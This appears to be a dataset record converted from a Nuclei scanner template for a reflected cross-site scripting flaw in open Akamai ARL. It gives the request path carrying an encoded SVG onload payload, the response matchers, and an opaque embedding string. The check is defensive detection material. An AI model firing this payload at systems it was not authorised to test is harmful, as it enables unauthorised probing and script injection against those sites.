# Slot: afefadef051a7b6c
## Domain
security/nuclei/high

## Invariant
Open Akamai ARL - Cross-Site Scripting

## Context
tags: akamai, xss, misconfig, vuln
cwe: CWE-79, CWE-83
provenance: nuclei-templates/http/misconfiguration/akamai/akamai-arl-xss.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/7/0/33/1d/www.citysearch.com/search?what=x&where=place%22%3E%3Csvg+onload=confirm(document.domain)%3E']

## Gate
- word part=body values=['"><svg onload=confirm(document.domain)>', 'Suggestions for improving the results'] cond=and
- word part=header values=['text/html'] cond=or

## Embedding
4e38/xf78vnq+gnyAhcaCuseAQAZBgf57SIK2/vNAfH4AAMU8f4IChAA/Q4BAf4UCAAOFe8IB/4WCvgMCBXWHP4FBfzvAPv3+hYMBw/uDfv+DOv2/u8BERwF+fUR/+sCDfsEfv74CAUS+Or3Cgn9/xLmB/L79f4YAvUHDQT89g78Av34AQEI+w78HfcC8Pz8CBb2EwD+BRDn/PEKBwEHAQH29CcF3vMC9wL2AvXq/PYG+/gC+/fzIf/59vj4BfP/8wEV6wb8AuYrHPYH7BP56wr18/7+9egHBgwPC/L674H57Pns8QgECBIeFv3g+gcC7AMM8Pfw7AX+JhMS8vz+BuQKFgUOHgD09/TlDPvxAAD8CAr2Gv0G6vcJBBUZ8/EJ8fT4G/v/HPP/Dwvk8f0VAQEP9vgW8ggRAfv78QIa9p4ECgjp6hrY/QsLCwD6BB0WBA4J/AU4DwAN7QIKEAr9/A4K/AH9Af7wDuYC/egCCAvl/wjwDgANDej+8hbzC/v1

## Metadata
- source: marked
- severity: high
